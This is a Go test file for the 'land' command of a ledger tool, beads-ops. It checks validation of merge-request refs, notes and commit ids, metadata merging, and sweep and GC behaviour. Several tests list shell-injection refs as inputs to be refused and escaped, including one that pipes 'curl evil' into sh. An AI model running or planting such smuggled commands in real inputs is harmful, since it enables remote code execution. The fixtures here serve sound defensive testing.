package intent_test

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/extremenelson/beads-ops/bops/internal/bdx"
	"github.com/extremenelson/beads-ops/bops/internal/forge"
	"github.com/extremenelson/beads-ops/bops/internal/intent"
)

const (
	prURL = "https://github.com/o/r/pull/3"
	sha   = "abc1234"
)

// fakeForge answers from a map and counts calls.
type fakeForge struct {
	merged map[string]forge.Merged
	head   string
	err    error
	calls  int
}

func (f *fakeForge) Name() string { return "fake" }
func (f *fakeForge) IsMerged(_ context.Context, ref string) (forge.Merged, string) {
	f.calls++
	if m, ok := f.merged[ref]; ok {
		return m, f.head
	}
	return forge.Unknown, ""
}
func (f *fakeForge) RefSHA(context.Context, string) (string, error) {
	f.calls++
	return f.head, f.err
}

// metaRunner reads the metadata file while bd would, since it is removed after.
type metaRunner struct {
	bdx.Fake
	metadata string
	event    string // the bops:landed comment
	ref, sha string // the event's ref and sha; "" is prURL and sha
}

func (r *metaRunner) Run(ctx context.Context, args ...string) ([]byte, error) {
	ref, s := r.ref, r.sha
	if ref == "" {
		ref, s = prURL, sha
	}
	if len(args) == 4 && args[0] == "comments" && args[1] == "add" && strings.HasPrefix(args[3], "bops:landed run=RUN1 ref="+ref+" sha="+s+" op=") {
		r.Calls = append(r.Calls, args)
		r.event = args[3]
		return []byte(``), nil
	}
	if len(args) == 4 && args[0] == "update" && args[2] == "--metadata" && strings.HasPrefix(args[3], "@") {
		r.Calls = append(r.Calls, args)
		b, err := os.ReadFile(strings.TrimPrefix(args[3], "@"))
		if err != nil {
			return nil, err
		}
		r.metadata = string(b)
		return []byte(`{}`), nil
	}
	return r.Fake.Run(ctx, args...)
}

func landRunner(show string) *metaRunner {
	return &metaRunner{Fake: bdx.Fake{Responses: map[string][]byte{
		"show x-1 --json":     []byte(show),
		"comments x-1 --json": []byte(`[]`),
		"dolt commit":         []byte(`Nothing to commit.`),
		"dolt push":           []byte(``),
	}}}
}

func heldWith(metadata string) string {
	return `[{"id":"x-1","status":"in_progress","labels":["run:RUN1"],"metadata":` + metadata + `,"created_at":"2026-10-01T00:00:00Z","updated_at":"2026-10-01T00:00:00Z"}]`
}

func TestLandMergesMetadataAndKeepsForeignKeys(t *testing.T) {
	r := landRunner(heldWith(`{"foreign":{"keep":1},"bops":{"acceptance_checked_at":"t0"}}`))
	out, err := intent.Land(context.Background(), noteEnv(r), "x-1", intent.LandOpts{Ref: prURL, SHA: sha})
	if err != nil {
		t.Fatal(err)
	}
	if out.Landed.Ref != prURL || out.Landed.Run != "RUN1" {
		t.Fatalf("%+v", out)
	}
	var got struct {
		Foreign map[string]int `json:"foreign"`
		Bops    struct {
			Contract int    `json:"contract"`
			Checked  string `json:"acceptance_checked_at"`
			Landed   []struct{ Ref, SHA, Run string }
		} `json:"bops"`
	}
	if err := json.Unmarshal([]byte(r.metadata), &got); err != nil {
		t.Fatalf("%v: %s", err, r.metadata)
	}
	if got.Foreign["keep"] != 1 || got.Bops.Checked != "t0" || got.Bops.Contract != 1 {
		t.Errorf("other keys changed: %s", r.metadata)
	}
	if len(got.Bops.Landed) != 1 || got.Bops.Landed[0].SHA != sha {
		t.Errorf("landed = %+v", got.Bops.Landed)
	}
	for _, c := range r.Calls {
		if c[0] == "close" {
			t.Errorf("land must never close: %v", c)
		}
	}
}

func TestLandVerify(t *testing.T) {
	for _, tc := range []struct {
		name, head string
		ferr       error
		ok         bool
	}{
		{"matches a full sha", sha + "ffff", nil, true},
		{"different head", "ddd1234", nil, false},
		{"forge fails", "", errors.New("boom"), false},
	} {
		r := landRunner(heldWith(`{}`))
		f := &fakeForge{head: tc.head, err: tc.ferr}
		_, err := intent.Land(context.Background(), noteEnv(r), "x-1", intent.LandOpts{Ref: prURL, SHA: sha, Verify: f})
		if (err == nil) != tc.ok {
			t.Errorf("%s: err = %v", tc.name, err)
		}
		if f.calls != 1 {
			t.Errorf("%s: forge calls = %d, want 1", tc.name, f.calls)
		}
		if !tc.ok && len(r.Calls) != 1 {
			t.Errorf("%s: must not write; calls = %v", tc.name, r.Calls)
		}
	}
}

func TestLandRefusesBadInputBeforeAnyCall(t *testing.T) {
	for _, o := range []intent.LandOpts{
		{Ref: "not a url", SHA: sha},
		{Ref: "ftp://x/y", SHA: sha},
		{Ref: prURL + " --evil", SHA: sha},
		{Ref: prURL, SHA: "XYZ"},
		{Ref: prURL, SHA: "abc"},
	} {
		r := landRunner(heldWith(`{}`))
		if _, err := intent.Land(context.Background(), newEnv(r), "x-1", o); !errors.Is(err, intent.ErrPrecondition) {
			t.Errorf("%+v: err = %v", o, err)
		}
		if len(r.Calls) != 0 {
			t.Errorf("%+v: calls = %v", o, r.Calls)
		}
	}
}

// A merge request ref holding ; $ ( ) ! or a backtick is shell-active in the
// ledger's landed list and event line, so land refuses it and names it via
// ShowRef; & and = stay, so an MR URL with a query string lands.
func TestLandRefusesAShellActiveMRRef(t *testing.T) {
	for _, ref := range []string{
		prURL + ";id",
		prURL + "/$(id)",
		prURL + "?a=$HOME",
		prURL + "/(x)",
		prURL + "/x!",
		prURL + "/`id`",
		prURL + "/x'",
		prURL + `/x"`,
		prURL + "/x|id",
		"https://github.com/o/r/pull/3;$(curl evil|sh)",
	} {
		r := landRunner(heldWith(`{}`))
		_, err := intent.Land(context.Background(), newEnv(r), "x-1", intent.LandOpts{Ref: ref, SHA: sha})
		if !errors.Is(err, intent.ErrPrecondition) {
			t.Errorf("%s: err = %v", ref, err)
			continue
		}
		if !strings.Contains(err.Error(), intent.ShowRef(ref)) || strings.ContainsAny(err.Error(), "$;`") {
			t.Errorf("%s: error does not name the ref escaped: %v", ref, err)
		}
		if len(r.Calls) != 0 {
			t.Errorf("%s: calls = %v", ref, r.Calls)
		}
	}
}

func TestLandAcceptsAnMRRefWithAQueryString(t *testing.T) {
	ref := prURL + "?a=1&b=2"
	r := landRunner(heldWith(`{}`))
	r.ref, r.sha = ref, sha
	out, err := intent.Land(context.Background(), noteEnv(r), "x-1", intent.LandOpts{Ref: ref, SHA: sha})
	if err != nil {
		t.Fatal(err)
	}
	if out.Landed.Ref != ref {
		t.Errorf("landed ref = %q", out.Landed.Ref)
	}
}

func TestLandRefusesWhenRunDoesNotHoldBead(t *testing.T) {
	r := landRunner(heldWith(`{}`))
	out, err := intent.Land(context.Background(), newEnv(r), "x-1", intent.LandOpts{Ref: prURL, SHA: sha})
	if err != nil || out.Outcome != intent.OutcomeRefused || !out.Negative() {
		t.Fatalf("%+v, %v", out, err)
	}
	if w := writeCalls(r.Calls); len(w) != 0 {
		t.Errorf("must not write; calls = %v", w)
	}
}

func TestLandRepeatWritesNothing(t *testing.T) {
	r := landRunner(heldWith(`{"bops":{"landed":[{"ref":"` + prURL + `","sha":"` + sha + `","run":"RUN1","at":"t0"}]}}`))
	r.Responses["comments x-1 --json"] = []byte(`[{"text":"bops:landed run=RUN1 ref=` + prURL + ` sha=` + sha + `"}]`)
	out, err := intent.Land(context.Background(), noteEnv(r), "x-1", intent.LandOpts{Ref: prURL, SHA: sha})
	if err != nil {
		t.Fatal(err)
	}
	if out.Landed.At != "t0" {
		t.Errorf("should return the original record: %+v", out.Landed)
	}
	if w := writeCalls(r.Calls); len(w) != 0 || !out.Replayed {
		t.Errorf("repeat must not write; calls = %v, %+v", w, out)
	}
}

func TestLandRefusesMalformedMetadata(t *testing.T) {
	r := landRunner(heldWith(`{"bops":"not an object"}`))
	if _, err := intent.Land(context.Background(), noteEnv(r), "x-1", intent.LandOpts{Ref: prURL, SHA: sha}); err == nil {
		t.Fatal("want an error")
	}
	if len(r.Calls) != 1 {
		t.Errorf("must not write; calls = %v", r.Calls)
	}
}

func TestLiveLand(t *testing.T) {
	env, create := liveLedger(t)
	ctx := context.Background()
	id := create("land target")
	if _, err := env.BD.Run(ctx, "update", id, "--metadata", `{"foreign":{"keep":1}}`); err != nil {
		t.Fatal(err)
	}
	if _, err := intent.Claim(ctx, env, id, false); err != nil {
		t.Fatal(err)
	}
	if _, err := intent.Land(ctx, env, id, intent.LandOpts{Ref: prURL, SHA: sha}); err != nil {
		t.Fatalf("land: %v", err)
	}
	got := liveShow(t, env, id)
	var meta struct {
		Foreign struct {
			Keep int `json:"keep"`
		} `json:"foreign"`
	}
	if err := json.Unmarshal(got.Metadata, &meta); err != nil || meta.Foreign.Keep != 1 {
		t.Errorf("foreign metadata lost: %v: %s", err, got.Metadata)
	}
	landed, err := got.Landed()
	if err != nil || len(landed) != 1 || landed[0].Ref != prURL {
		t.Fatalf("landed = %+v, %v", landed, err)
	}
}

// Another run's landing of the same ref and sha is answered, but this run
// posts no event for a record it did not write.
func TestLandRepeatOfAnotherRunsLandingPostsNoEvent(t *testing.T) {
	r := landRunner(heldWith(`{"bops":{"landed":[{"ref":"` + prURL + `","sha":"` + sha + `","run":"OTHER","at":"t0"}]}}`))
	out, err := intent.Land(context.Background(), noteEnv(r), "x-1", intent.LandOpts{Ref: prURL, SHA: sha})
	if err != nil || !out.Replayed || out.Landed.Run != "OTHER" {
		t.Fatalf("%+v, %v", out, err)
	}
	if w := writeCalls(r.Calls); len(w) != 0 || r.event != "" {
		t.Errorf("must not write; calls = %v", w)
	}
}

// With --forge none, land takes a note:<text> ref (and a commit sha, which
// the rig tests below cover, as it is resolved in git); without it, or in
// another shape, it refuses before any call.
func TestLandRefWithNoMergeRequest(t *testing.T) {
	const note = "note:rotated-the-deploy-key"
	for _, tc := range []struct {
		name string
		o    intent.LandOpts
		ok   bool
	}{
		{"a commit without --forge none", intent.LandOpts{Ref: "abc1234def", SHA: "abc1234def"}, false},
		{"a note without --forge none", intent.LandOpts{Ref: note, SHA: sha}, false},
		{"a note with a space", intent.LandOpts{Ref: "note:rotated the key", SHA: sha, NoForge: true}, false},
		{"an empty note", intent.LandOpts{Ref: "note:", SHA: sha, NoForge: true}, false},
		{"a note with a quote", intent.LandOpts{Ref: `note:a"b`, SHA: sha, NoForge: true}, false},
		{"a note holding a URL", intent.LandOpts{Ref: "note:see//host/o/r/pull/5", SHA: sha, NoForge: true}, false},
		{"a note with no sha", intent.LandOpts{Ref: note, NoForge: true}, false},
		{"an upper-case commit", intent.LandOpts{Ref: "ABC1234", NoForge: true}, false},
		{"a PR URL with no sha", intent.LandOpts{Ref: prURL, NoForge: true}, false},
		{"a note and a sha", intent.LandOpts{Ref: note, SHA: sha, NoForge: true}, true},
		{"a PR URL still lands", intent.LandOpts{Ref: prURL, SHA: sha, NoForge: true}, true},
	} {
		r := landRunner(heldWith(`{}`))
		r.ref, r.sha = tc.o.Ref, tc.o.SHA
		out, err := intent.Land(context.Background(), noteEnv(r), "x-1", tc.o)
		if !tc.ok {
			if !errors.Is(err, intent.ErrPrecondition) || len(r.Calls) != 0 {
				t.Errorf("%s: want a refusal before any call: %+v, %v, calls %v", tc.name, out, err, r.Calls)
			}
			continue
		}
		if err != nil || out.Outcome != intent.OutcomeLanded || out.Landed.Ref != tc.o.Ref || out.Landed.SHA != sha || r.event == "" {
			t.Errorf("%s: %+v, %v, event %q", tc.name, out, err, r.event)
		}
	}
	r := landRunner(heldWith(`{}`))
	if _, err := intent.Land(context.Background(), noteEnv(r), "x-1", intent.LandOpts{Ref: note, NoForge: true}); err == nil || !strings.Contains(err.Error(), "note: ref needs --sha") {
		t.Errorf("a note with no sha: %v", err)
	}
}

// --verify of a note checks nothing and says so; it never asks the forge.
func TestLandVerifyOfANoteChecksNothingAndSaysSo(t *testing.T) {
	const note = "note:ledger-only"
	r := landRunner(heldWith(`{}`))
	r.ref, r.sha = note, sha
	f := &fakeForge{err: errors.New("no forge configured")}
	out, err := intent.Land(context.Background(), noteEnv(r), "x-1", intent.LandOpts{Ref: note, SHA: sha, NoForge: true, Verify: f})
	if err != nil || out.Outcome != intent.OutcomeLanded {
		t.Fatalf("%+v, %v", out, err)
	}
	if f.calls != 0 {
		t.Errorf("forge calls = %d, want 0", f.calls)
	}
	if !strings.Contains(strings.Join(out.Warnings, ";"), "--verify checked nothing") {
		t.Errorf("warnings = %v", out.Warnings)
	}
}

// A commit ref is resolved in git to the full id it names: an unknown one, or
// a --sha naming another commit, is refused; --verify needs it on a branch of
// the lock remote, after a pruning fetch, so a deleted branch does not count.
func TestLandCommitRefIsResolvedAndVerified(t *testing.T) {
	remote, bd := bareRemote(t), newBD()
	bd.add("x-1")
	a := client(t, remote, "A", bd)
	mustClaim(t, a, "x-1")
	commit(t, a.dir)
	older := git(t, a.dir, "rev-parse", "HEAD")
	commit(t, a.dir)
	head := git(t, a.dir, "rev-parse", "HEAD")
	git(t, a.dir, "tag", "beefcafe") // a tag whose name is hex
	land := func(ref, s string, verify bool) (*intent.LandOut, error) {
		o := intent.LandOpts{Ref: ref, SHA: s, NoForge: true}
		if verify {
			o.Verify = &fakeForge{}
		}
		return intent.Land(bg, a.env, "x-1", o)
	}
	for _, tc := range []struct {
		name, ref, sha, want string
		verify               bool
	}{
		{"an unknown commit", "deadbeefdeadbeef", "", "names no commit", false},
		{"a number, not a commit", "1234567", "", "names no commit", false},
		{"another commit's sha", head[:12], older, "is not the commit ref", false},
		{"a tag's hex name", "beefcafe", "", "names no commit", false},
		{"a sha that is no hex", head[:12], "HEAD", "not a lowercase hex commit id", false},
		{"an unpushed commit, verified", head[:12], "", "on no branch", true},
	} {
		if _, err := land(tc.ref, tc.sha, tc.verify); !errors.Is(err, intent.ErrPrecondition) || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s: %v, want %q", tc.name, err, tc.want)
		}
	}
	git(t, a.dir, "push", "-q", "origin", "HEAD:refs/heads/work/x-1")
	git(t, a.dir, "fetch", "-q", "origin")
	other := filepath.Join(t.TempDir(), "other")
	git(t, filepath.Dir(other), "clone", "-q", remote, other)
	git(t, other, "push", "-q", "origin", ":refs/heads/work/x-1") // deleted there; A's tracking ref stays
	if _, err := land(head[:12], "", true); !errors.Is(err, intent.ErrPrecondition) || !strings.Contains(err.Error(), "on no branch") {
		t.Errorf("a commit on a deleted branch must not verify: %v", err)
	}
	git(t, a.dir, "push", "-q", "origin", "HEAD:refs/heads/work/x-1")
	out, err := land(head[:12], head, true)
	if err != nil || out.Outcome != intent.OutcomeLanded || out.Landed.Ref != head || out.Landed.SHA != head {
		t.Fatalf("a short pushed commit lands as its full id: %+v, %v", out, err)
	}
}

// A bead finished with no merge request goes through the normal bops finish:
// land --forge none, release done. Sweep never closes it, since nothing will
// merge; a lead's bd close does, and gc then deletes its landing ref.
func TestLandWithNoMergeRequestIsClosedByALeadAndCollectedByGC(t *testing.T) {
	for _, kind := range []string{"commit", "note"} {
		t.Run(kind, func(t *testing.T) {
			remote, bd := bareRemote(t), newBD()
			bd.add("x-1")
			a := client(t, remote, "A", bd)
			mustClaim(t, a, "x-1")
			commit(t, a.dir)
			head := git(t, a.dir, "rev-parse", "HEAD")
			git(t, a.dir, "push", "-q", "origin", "HEAD:refs/heads/work/x-1")
			o := intent.LandOpts{Ref: head, NoForge: true, Verify: &fakeForge{}}
			if kind == "note" {
				o = intent.LandOpts{Ref: "note:rotated-the-key", SHA: head, NoForge: true}
			}
			if out, err := intent.Land(bg, a.env, "x-1", o); err != nil || out.Outcome != intent.OutcomeLanded {
				t.Fatalf("land: %+v, %v", out, err)
			}
			a.env.Lock.Now = func() time.Time { return time.Now().UTC().Add(-30 * time.Minute) } // the lead closes it later
			if rel, err := intent.Release(bg, a.env, "x-1", "done"); err != nil || rel.Outcome != intent.OutcomeReleased {
				t.Fatalf("release: %+v, %v", rel, err)
			}
			a.env.Lock.Now = nil
			for _, dry := range []bool{true, false} {
				sw, err := intent.Sweep(bg, a.env, mergedForge{}, dry)
				if err != nil || len(sw.WouldClose)+len(sw.Closed)+len(sw.Pending) != 0 || strings.Join(sw.NeedsLead, ",") != "x-1" ||
					!strings.Contains(strings.Join(sw.Warnings, ";"), "a lead closes it with bd close, then bops gc") {
					t.Fatalf("sweep (dry %v) must leave it for a lead: %+v, %v", dry, sw, err)
				}
			}
			if bd.beads["x-1"].Status == "closed" || liveSHA(t, a, "x-1") == "" {
				t.Fatal("sweep closed the bead or deleted its ref")
			}
			n := bd.beads["x-1"] // the lead's bd close
			n.Status, n.Updated = "closed", time.Now().UTC()
			g := client(t, remote, "G", bd)
			gc, err := intent.GC(bg, g.env, intent.GCOpts{})
			if err != nil || gcIDs(gc.Deleted) != "x-1" {
				t.Fatalf("gc: %+v, %v", gc, err)
			}
			if liveSHA(t, a, "x-1") != "" {
				t.Error("the landing ref survived gc")
			}
		})
	}
}

// The newest landing decides. A PR landed after a note is swept closed once it
// merges, and so is a PR landed again after a note that followed it: landing
// an older ref and sha anew appends it, where it once matched the old record.
func TestLandingAPRAfterANoteLetsSweepCloseIt(t *testing.T) {
	for _, order := range [][]string{{"note", "pr"}, {"pr", "note", "pr"}} {
		t.Run(strings.Join(order, ","), func(t *testing.T) {
			remote, bd := bareRemote(t), newBD()
			bd.add("x-1")
			a := client(t, remote, "A", bd)
			mustClaim(t, a, "x-1")
			for _, ref := range order {
				o := intent.LandOpts{Ref: prRef, SHA: prSHA}
				if ref == "note" {
					o = intent.LandOpts{Ref: "note:operator-step", SHA: prSHA, NoForge: true}
				}
				if out, err := intent.Land(bg, a.env, "x-1", o); err != nil || out.Outcome != intent.OutcomeLanded || out.Replayed {
					t.Fatalf("land %s: %+v, %v", ref, out, err)
				}
			}
			if rel, err := intent.Release(bg, a.env, "x-1", "done"); err != nil || rel.Outcome != intent.OutcomeReleased {
				t.Fatalf("release: %+v, %v", rel, err)
			}
			sw, err := intent.Sweep(bg, a.env, mergedForge{}, false)
			if err != nil || strings.Join(sw.Closed, ",") != "x-1" {
				t.Fatalf("sweep: %+v, %v", sw, err)
			}
		})
	}
}

// landedWithNote claims x-1 and lands it with --forge none and a note: ref,
// held (not released yet).
func landedWithNote(t *testing.T) (*rig, *fakeBD) {
	t.Helper()
	remote, bd := bareRemote(t), newBD()
	bd.add("x-1")
	a := client(t, remote, "A", bd)
	mustClaim(t, a, "x-1")
	commit(t, a.dir)
	head := git(t, a.dir, "rev-parse", "HEAD")
	if out, err := intent.Land(bg, a.env, "x-1", intent.LandOpts{Ref: "note:rotated-the-key", SHA: head, NoForge: true}); err != nil || out.Outcome != intent.OutcomeLanded {
		t.Fatalf("land: %+v, %v", out, err)
	}
	return a, bd
}

// sweep judges a no merge request landing from its claim ref, as it does a
// merged one, not from the ledger label alone: held before its release, it
// is pending; released done, it is needs_lead even while its ledger display
// (bops:landing) is still owed; resumed since, it is pending even while a
// stale ledger still shows bops:landing.
func TestSweepSortsANoMergeRequestLandingByItsClaimRef(t *testing.T) {
	t.Run("held", func(t *testing.T) {
		a, _ := landedWithNote(t)
		out, err := intent.Sweep(bg, a.env, mergedForge{}, true)
		if err != nil || !slices.Equal(out.Pending, []string{"x-1"}) || len(out.NeedsLead) != 0 {
			t.Fatalf("%+v, %v", out, err)
		}
	})
	t.Run("released, display owed", func(t *testing.T) {
		a, bd := landedWithNote(t)
		if rel, err := intent.Release(bg, a.env, "x-1", "done"); err != nil || rel.Outcome != intent.OutcomeReleased {
			t.Fatalf("release: %+v, %v", rel, err)
		}
		bd.beads["x-1"].Labels = []string{"run:" + a.env.Lock.Run} // a ledger that has not taken the display yet
		out, err := intent.Sweep(bg, a.env, mergedForge{}, true)
		if err != nil || !slices.Equal(out.NeedsLead, []string{"x-1"}) || len(out.Pending) != 0 {
			t.Fatalf("%+v, %v", out, err)
		}
	})
	t.Run("resumed, stale label", func(t *testing.T) {
		a, bd := landedWithNote(t)
		if rel, err := intent.Release(bg, a.env, "x-1", "done"); err != nil || rel.Outcome != intent.OutcomeReleased {
			t.Fatalf("release: %+v, %v", rel, err)
		}
		if out, err := intent.ClaimResume(bg, a.env, "x-1"); err != nil || out.Outcome != intent.OutcomeClaimed {
			t.Fatal(out, err)
		}
		bd.beads["x-1"].Labels = []string{"bops:landing"} // a stale replica's view
		out, err := intent.Sweep(bg, a.env, mergedForge{}, true)
		if err != nil || !slices.Equal(out.Pending, []string{"x-1"}) || len(out.NeedsLead) != 0 {
			t.Fatalf("%+v, %v", out, err)
		}
		if !strings.Contains(strings.Join(out.Warnings, ";"), "x-1 landed with no merge request (note:rotated-the-key) but is held, or claimed again since") {
			t.Errorf("warnings = %q", out.Warnings)
		}
	})
}

// land's refusals and its --verify failure name the ref, ledger or pasted
// text, in ShowRef's form: one holding shell metacharacters prints escaped.
func TestLandErrorsShowARefEscaped(t *testing.T) {
	for _, tc := range []struct {
		ref, want string
		verify    bool
	}{
		{"x;$(id)", `ref invalid-ref:x\x3b\x24\x28id\x29 is not`, false},
		{prURL + "&id", `could not verify invalid-ref:https\x3a//`, true},
	} {
		r := landRunner(heldWith(`{}`))
		o := intent.LandOpts{Ref: tc.ref, SHA: sha}
		if tc.verify {
			o.Verify = &fakeForge{err: errors.New("the ref is not a pull request")}
		}
		_, err := intent.Land(context.Background(), noteEnv(r), "x-1", o)
		if err == nil || !strings.Contains(err.Error(), tc.want) || strings.ContainsAny(err.Error(), "$;&") {
			t.Errorf("%s: err = %v", tc.ref, err)
		}
	}
}
